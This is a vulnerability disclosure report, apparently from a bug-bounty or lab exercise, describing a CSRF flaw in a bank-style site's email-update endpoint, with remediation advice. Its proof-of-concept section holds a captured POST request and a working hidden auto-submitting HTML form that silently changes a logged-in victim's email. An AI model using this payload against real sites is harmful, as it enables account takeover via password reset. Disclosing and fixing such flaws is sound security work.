## Title
NeoBank - CSRF in Email Address Update Endpoint

## Description
**Affected URL:** https://preferences.pwnedbox.site/index.php?action=settings

A Cross-Site Request Forgery (CSRF) vulnerability exists in the account settings email update endpoint (`/index.php?action=settings`) on `preferences.pwnedbox.site`. When an authenticated user submits a request to update their email address, the server relies solely on the `PHPSESSID` session cookie for authentication and does not validate an anti-CSRF token or check request origin headers. By tricking a logged-in user into visiting a malicious webpage containing a hidden auto-submitting form, an attacker can silently change the victim's email address to an attacker-controlled address.

## Steps to Reproduce
1. Log in to an account on `https://preferences.pwnedbox.site/` and navigate to **Settings** (`https://preferences.pwnedbox.site/index.php?action=settings`).
2. Enter a new email address (e.g., `test123@mail.com`), click **Update Email**, and intercept the `POST /index.php?action=settings` request in a proxy tool (e.g., Burp Suite) to confirm no CSRF token is present.
3. Generate and host an HTML page containing an auto-submitting form targeting `https://preferences.pwnedbox.site/index.php?action=settings` with `new_email` set to `test123@mail.com`.
4. Open the crafted HTML page in the same browser while authenticated to `preferences.pwnedbox.site` and observe the victim's account email update silently (`?action=settings&updated=1`).

## POC (Proof of Concept)
**Target Endpoint:** `https://preferences.pwnedbox.site/index.php?action=settings`

**HTTP Request (Triggered Cross-Site):**
```http
POST /index.php?action=settings HTTP/2
Host: preferences.pwnedbox.site
Cookie: PHPSESSID=109463baf499a788f3630b0a04de3f5f
Content-Type: application/x-www-form-urlencoded
Content-Length: 28

new_email=test123%40mail.com
```

**CSRF HTML Payload:**
```html
<html>
  <body onload="document.forms['csrf-poc'].submit()">
    <form hidden name="csrf-poc" method="POST" action="[https://preferences.pwnedbox.site/index.php?action=settings](https://preferences.pwnedbox.site/index.php?action=settings)">
      <input type="hidden" name="new_email" value="test123@mail.com"/>
      <input type="submit" value="Submit">
    </form>
  </body>
</html>
```

**Visual Evidence:**
- Account Settings page (`preferences.pwnedbox.site/index.php?action=settings`) showing the **Update Email Address** form prior to exploitation.
  <img width="1897" height="941" alt="image" src="https://github.com/user-attachments/assets/6a0a0acb-6b39-4859-803a-a03ad9e52bf1" /><br><br>

- Burp Suite capture of `POST /index.php?action=settings` containing only `new_email=test123%40mail.com` with no CSRF token parameter.
  <img width="1575" height="901" alt="image" src="https://github.com/user-attachments/assets/bbd7f093-2ddb-47c1-99b2-9337525b3a6c" /><br><br>

- CSRF PoC Generator showing the auto-submitting HTML form crafted for the vulnerable request.
  <img width="1872" height="711" alt="Screenshot 2026-11-30 161201" src="https://github.com/user-attachments/assets/81721196-2b5b-429c-915f-2f3cc0a2afe7" /><br><br>

- Account Settings confirmation page (`preferences.pwnedbox.site/index.php?action=settings&updated=1`) displaying *"Your email address has been updated successfully."* with **CURRENT EMAIL** changed to `test123@mail.com`.
  <img width="1842" height="707" alt="image" src="https://github.com/user-attachments/assets/909e3dc3-c0c4-4a43-975d-9a853d6ae346" /><br>


## Impact
Because the email update request lacks CSRF protection and requires no current password or verification on the existing email:
- **Silent Account Takeover:** Attackers can overwrite the victim's registered email address and subsequently use the password reset feature to gain full, persistent control over the account.
- **Loss of Account Access & Alerts:** The legitimate user is locked out of account recovery and ceases receiving security or banking notifications.

## Remediation
1. **Implement Anti-CSRF Tokens:** Generate a cryptographically random, per-session or per-request CSRF token, embed it as a hidden field in the settings form, and validate it server-side using a constant-time comparison (`hash_equals()`) before updating the email.
2. **Enforce `SameSite` Cookie Attributes:** Configure `PHPSESSID` with `SameSite=Lax` or `SameSite=Strict` (alongside `HttpOnly` and `Secure`) so browsers omit the session cookie on cross-site form submissions.
3. **Require Password Confirmation & Email Verification:** Require the user's current password to authorize email changes and send a verification link to the new address (and an alert to the old address) before applying the change.
